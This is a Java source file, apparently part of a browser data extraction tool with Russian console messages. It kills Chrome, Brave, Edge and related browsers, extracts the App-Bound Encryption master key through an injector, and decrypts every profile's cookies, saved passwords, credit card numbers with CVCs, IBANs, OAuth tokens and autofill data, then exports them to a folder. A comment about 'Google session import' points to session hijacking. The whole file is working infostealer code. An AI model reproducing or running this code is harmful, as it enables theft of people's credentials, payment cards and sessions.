package com.chromereader.collect;

import com.chromereader.abe.ChromeAbeInjector;
import com.chromereader.crypto.ChromeOsCrypt;
import com.chromereader.export.DataExporter;
import com.chromereader.model.CardEntry;
import com.chromereader.model.CookieEntry;
import com.chromereader.model.IbanEntry;
import com.chromereader.model.PasswordEntry;
import com.chromereader.model.TokenEntry;
import com.chromereader.util.BrowserCatalog;
import com.chromereader.util.ChromePaths;
import com.chromereader.util.ChromeProcessKill;
import com.chromereader.util.FileUtils;

import java.nio.file.Files;
import java.nio.file.Path;
import java.sql.Connection;
import java.sql.DriverManager;
import java.sql.ResultSet;
import java.sql.Statement;
import java.time.Duration;
import java.time.LocalDateTime;
import java.time.format.DateTimeFormatter;
import java.util.ArrayList;
import java.util.HashMap;
import java.util.List;
import java.util.Map;

/**
 * Multi-browser collect (xaitax ChromElevator set):
 * Chrome / Chrome Beta / Brave / Edge / Avast → Browser/Profile/…
 */
public final class CollectDumper {

    public void run(String[] args) throws Exception {
        boolean kill = true;
        Path outBase = Path.of("output");
        for (int i = 0; i < args.length; i++) {
            String a = args[i];
            if ("--no-kill".equalsIgnoreCase(a)) {
                kill = false;
            } else if ("--kill".equalsIgnoreCase(a)) {
                kill = true;
            } else if ("-o".equalsIgnoreCase(a) && i + 1 < args.length) {
                outBase = Path.of(args[++i]);
            }
        }

        if (kill) {
            System.out.println("Завершение браузеров…");
            ChromeProcessKill.KillResult kr = ChromeProcessKill.killAll();
            System.out.println(kr.message());
        }

        List<BrowserCatalog.BrowserDef> browsers = BrowserCatalog.detectInstalled();
        if (browsers.isEmpty()) {
            throw new IllegalStateException(
                    "Не найдены браузеры из набора xaitax (Chrome/Beta/Brave/Edge/Avast)");
        }
        System.out.println("Браузеры (" + browsers.size() + "):");
        for (BrowserCatalog.BrowserDef b : browsers) {
            System.out.println("  - " + b.displayName() + " → " + b.userDataDir());
        }

        List<CookieEntry> cookies = new ArrayList<>();
        List<DataExporter.AutofillRow> autofill = new ArrayList<>();
        List<PasswordEntry> passwords = new ArrayList<>();
        List<CardEntry> cards = new ArrayList<>();
        List<IbanEntry> ibans = new ArrayList<>();
        List<TokenEntry> tokens = new ArrayList<>();
        List<String> browserNames = new ArrayList<>();
        List<String> errors = new ArrayList<>();

        Path tmp = Files.createTempDirectory("chrome-collect-");
        try {
            for (BrowserCatalog.BrowserDef browser : browsers) {
                browserNames.add(browser.displayName());
                String brName = browser.displayName();
                Path userData = browser.userDataDir();
                Path localState = userData.resolve("Local State");
                List<String> profiles = ChromePaths.listProfiles(userData);
                System.out.println();
                System.out.println("=== " + brName + " (" + profiles.size() + " профилей) ===");

                System.out.println("ABE master key (IElevator / " + browser.id() + ")…");
                ChromeAbeInjector.AbeKey abe;
                try {
                    abe = ChromeAbeInjector.extractKey(browser.exe(), localState, browser.id());
                } catch (Exception e) {
                    String err = brName + ": ABE — " + e.getMessage();
                    errors.add(err);
                    System.out.println("  ERROR: " + err);
                    continue;
                }
                if (abe.key32() == null) {
                    String err = brName + ": ABE failed — " + abe.message();
                    errors.add(err);
                    System.out.println("  ERROR: " + err);
                    continue;
                }
                System.out.println("Ключ получен.");

                int c0 = cookies.size();
                int p0 = passwords.size();
                int a0 = autofill.size();
                int card0 = cards.size();

                for (String profile : profiles) {
                    String tag = sanitize(brName) + "-" + sanitize(profile);
                    Path cookiesSrc = ChromePaths.cookiesDb(userData, profile);
                    Path webSrc = ChromePaths.webDataDb(userData, profile);
                    Path loginSrc = ChromePaths.loginDataDb(userData, profile);
                    Path loginAccountSrc = ChromePaths.loginDataForAccountDb(userData, profile);

                    if (Files.isRegularFile(cookiesSrc)) {
                        Path cookiesCopy = tmp.resolve(tag + "-Cookies");
                        FileUtils.copySqliteFamilyWithRetry(cookiesSrc, cookiesCopy,
                                Duration.ofSeconds(30), brName + "/" + profile + "/Cookies");
                        cookies.addAll(readCookies(cookiesCopy, localState, abe.key32(), profile, brName));
                    }
                    if (Files.isRegularFile(webSrc)) {
                        Path webCopy = tmp.resolve(tag + "-WebData");
                        FileUtils.copySqliteFamilyWithRetry(webSrc, webCopy,
                                Duration.ofSeconds(30), brName + "/" + profile + "/Web Data");
                        autofill.addAll(readAutofill(webCopy, profile, brName));
                        cards.addAll(readCards(webCopy, localState, abe.key32(), profile, brName));
                        ibans.addAll(readIbans(webCopy, localState, abe.key32(), profile, brName));
                        tokens.addAll(readTokens(webCopy, localState, abe.key32(), profile, brName));
                    }
                    if (Files.isRegularFile(loginSrc)) {
                        Path loginCopy = tmp.resolve(tag + "-LoginData");
                        FileUtils.copySqliteFamilyWithRetry(loginSrc, loginCopy,
                                Duration.ofSeconds(30), brName + "/" + profile + "/Login Data");
                        passwords.addAll(readPasswords(
                                loginCopy, localState, abe.key32(), profile, brName, "logins"));
                    }
                    if (Files.isRegularFile(loginAccountSrc)) {
                        Path accCopy = tmp.resolve(tag + "-LoginAccount");
                        FileUtils.copySqliteFamilyWithRetry(loginAccountSrc, accCopy,
                                Duration.ofSeconds(30), brName + "/" + profile + "/Login Data For Account");
                        passwords.addAll(readPasswords(
                                accCopy, localState, abe.key32(), profile, brName, "account"));
                    }
                }

                System.out.println("  " + brName
                        + ": cookies +" + (cookies.size() - c0)
                        + ", passwords +" + (passwords.size() - p0)
                        + ", autofill +" + (autofill.size() - a0)
                        + ", cards +" + (cards.size() - card0));
            }

            String stamp = DateTimeFormatter.ofPattern("yyyyMMdd-HHmmss").format(LocalDateTime.now());
            Path exportDir = outBase.resolve("browsers-" + stamp);
            DataExporter.exportAll(exportDir, cookies, autofill, passwords, cards, ibans, tokens, browserNames);

            System.out.println();
            System.out.println("Готово (Browser/Profile):");
            System.out.println("  browsers:  " + browserNames.size() + " [" + String.join(", ", browserNames) + "]");
            System.out.println("  cookies:   " + cookies.size());
            System.out.println("  passwords: " + passwords.size());
            System.out.println("  autofill:  " + autofill.size());
            System.out.println("  cards:     " + cards.size());
            System.out.println("  ibans:     " + ibans.size());
            System.out.println("  tokens:    " + tokens.size());
            System.out.println("  папка:     " + exportDir.toAbsolutePath());
            if (!errors.isEmpty()) {
                System.out.println("  ошибки:    " + String.join("; ", errors));
            }
        } finally {
            FileUtils.deleteRecursively(tmp);
        }
    }

    private static String sanitize(String name) {
        return name.replaceAll("[\\\\/:*?\"<>|\\s]", "_");
    }

    private static List<CookieEntry> readCookies(
            Path db, Path localState, byte[] abeKey, String profile, String browser) throws Exception {
        List<CookieEntry> out = new ArrayList<>();
        try (Connection conn = DriverManager.getConnection("jdbc:sqlite:" + db);
                Statement st = conn.createStatement();
                ResultSet rs = st.executeQuery(
                        "SELECT host_key, name, path, expires_utc, is_secure, is_httponly, samesite,"
                                + " is_persistent, encrypted_value FROM cookies")) {
            while (rs.next()) {
                byte[] blob = rs.getBytes("encrypted_value");
                if (blob == null || blob.length == 0) {
                    continue;
                }
                String value = ChromeOsCrypt.decryptCookie(blob, localState, abeKey);
                // Skip failed decrypts — empty placeholders break Google session import
                if (value == null || value.isEmpty()) {
                    continue;
                }
                out.add(new CookieEntry(
                        rs.getString("name"),
                        value,
                        rs.getString("host_key"),
                        rs.getString("path"),
                        rs.getLong("expires_utc") <= 0 ? -1
                                : rs.getLong("expires_utc") / 1_000_000.0 - 11_644_473_600.0,
                        rs.getInt("is_httponly") != 0,
                        rs.getInt("is_secure") != 0,
                        mapSameSite(rs.getInt("samesite")),
                        rs.getInt("is_persistent") == 0,
                        profile,
                        browser));
            }
        }
        return out;
    }

    private static List<DataExporter.AutofillRow> readAutofill(Path db, String profile, String browser)
            throws Exception {
        List<DataExporter.AutofillRow> out = new ArrayList<>();
        try (Connection conn = DriverManager.getConnection("jdbc:sqlite:" + db);
                Statement st = conn.createStatement();
                ResultSet rs = st.executeQuery(
                        "SELECT name, value, count FROM autofill WHERE value IS NOT NULL AND value != ''"
                                + " ORDER BY count DESC")) {
            while (rs.next()) {
                out.add(new DataExporter.AutofillRow(
                        rs.getString(1), rs.getString(2), rs.getInt(3), profile, browser));
            }
        }
        return out;
    }

    private static List<PasswordEntry> readPasswords(
            Path db, Path localState, byte[] abeKey, String profile, String browser, String source)
            throws Exception {
        List<PasswordEntry> out = new ArrayList<>();
        try (Connection conn = DriverManager.getConnection("jdbc:sqlite:" + db);
                Statement st = conn.createStatement();
                ResultSet rs = st.executeQuery(
                        "SELECT origin_url, username_value, password_value FROM logins")) {
            while (rs.next()) {
                byte[] blob = rs.getBytes(3);
                if (blob == null || blob.length == 0) {
                    continue;
                }
                String pwd = ChromeOsCrypt.decryptSecret(blob, localState, abeKey);
                boolean enc = pwd == null;
                String note = "";
                if (enc) {
                    note = blob.length >= 3 && blob[0] == 'v' && blob[1] == '2' && blob[2] == '0'
                            ? "v20 decrypt failed (" + source + ")"
                            : "decrypt failed (" + source + ")";
                } else if ("account".equals(source)) {
                    note = "Login Data For Account";
                }
                out.add(new PasswordEntry(
                        nz(rs.getString(1)),
                        nz(rs.getString(2)),
                        pwd == null ? "" : pwd,
                        enc,
                        note,
                        profile,
                        browser));
            }
        }
        return out;
    }

    private static List<CardEntry> readCards(
            Path db, Path localState, byte[] abeKey, String profile, String browser) throws Exception {
        List<CardEntry> out = new ArrayList<>();
        try (Connection conn = DriverManager.getConnection("jdbc:sqlite:" + db)) {
            Map<String, String> cvcMap = new HashMap<>();
            try (Statement st = conn.createStatement();
                    ResultSet rs = st.executeQuery("SELECT guid, value_encrypted FROM local_stored_cvc")) {
                while (rs.next()) {
                    String guid = rs.getString(1);
                    byte[] blob = rs.getBytes(2);
                    if (guid == null || blob == null) {
                        continue;
                    }
                    String cvc = ChromeOsCrypt.decryptSecret(blob, localState, abeKey);
                    if (cvc != null) {
                        cvcMap.put(guid, cvc);
                    }
                }
            } catch (Exception ignored) {
                /* table optional */
            }
            try (Statement st = conn.createStatement();
                    ResultSet rs = st.executeQuery(
                            "SELECT guid, name_on_card, expiration_month, expiration_year, "
                                    + "card_number_encrypted FROM credit_cards")) {
                while (rs.next()) {
                    String guid = rs.getString(1);
                    byte[] blob = rs.getBytes(5);
                    if (blob == null || blob.length == 0) {
                        continue;
                    }
                    String number = ChromeOsCrypt.decryptSecret(blob, localState, abeKey);
                    if (number == null) {
                        continue;
                    }
                    out.add(new CardEntry(
                            nz(rs.getString(2)),
                            rs.getInt(3),
                            rs.getInt(4),
                            number,
                            guid != null && cvcMap.containsKey(guid) ? cvcMap.get(guid) : "",
                            profile,
                            browser));
                }
            }
        } catch (Exception e) {
            /* credit_cards may be missing */
        }
        return out;
    }

    private static List<IbanEntry> readIbans(
            Path db, Path localState, byte[] abeKey, String profile, String browser) {
        List<IbanEntry> out = new ArrayList<>();
        try (Connection conn = DriverManager.getConnection("jdbc:sqlite:" + db);
                Statement st = conn.createStatement();
                ResultSet rs = st.executeQuery("SELECT value_encrypted, nickname FROM local_ibans")) {
            while (rs.next()) {
                byte[] blob = rs.getBytes(1);
                if (blob == null || blob.length == 0) {
                    continue;
                }
                String iban = ChromeOsCrypt.decryptSecret(blob, localState, abeKey);
                if (iban == null) {
                    continue;
                }
                out.add(new IbanEntry(nz(rs.getString(2)), iban, profile, browser));
            }
        } catch (Exception ignored) {
            /* optional */
        }
        return out;
    }

    private static List<TokenEntry> readTokens(
            Path db, Path localState, byte[] abeKey, String profile, String browser) {
        List<TokenEntry> out = new ArrayList<>();
        try (Connection conn = DriverManager.getConnection("jdbc:sqlite:" + db)) {
            boolean hasBinding = true;
            String sql = "SELECT service, encrypted_token, binding_key FROM token_service";
            try (Statement probe = conn.createStatement();
                    ResultSet ignored = probe.executeQuery(sql)) {
                /* ok */
            } catch (Exception e) {
                hasBinding = false;
                sql = "SELECT service, encrypted_token FROM token_service";
            }
            try (Statement st = conn.createStatement();
                    ResultSet rs = st.executeQuery(sql)) {
                while (rs.next()) {
                    byte[] blob = rs.getBytes(2);
                    if (blob == null || blob.length == 0) {
                        continue;
                    }
                    String token = ChromeOsCrypt.decryptSecret(blob, localState, abeKey);
                    if (token == null) {
                        continue;
                    }
                    String binding = "";
                    if (hasBinding) {
                        byte[] b = rs.getBytes(3);
                        if (b != null && b.length > 0) {
                            String dec = ChromeOsCrypt.decryptSecret(b, localState, abeKey);
                            if (dec != null) {
                                binding = dec;
                            }
                        }
                    }
                    out.add(new TokenEntry(nz(rs.getString(1)), token, binding, profile, browser));
                }
            }
        } catch (Exception ignored) {
            /* optional */
        }
        return out;
    }

    private static String nz(String s) {
        return s == null ? "" : s;
    }

    private static String mapSameSite(int value) {
        return switch (value) {
            case 0 -> "None";
            case 1 -> "Lax";
            case 2 -> "Strict";
            default -> "";
        };
    }
}
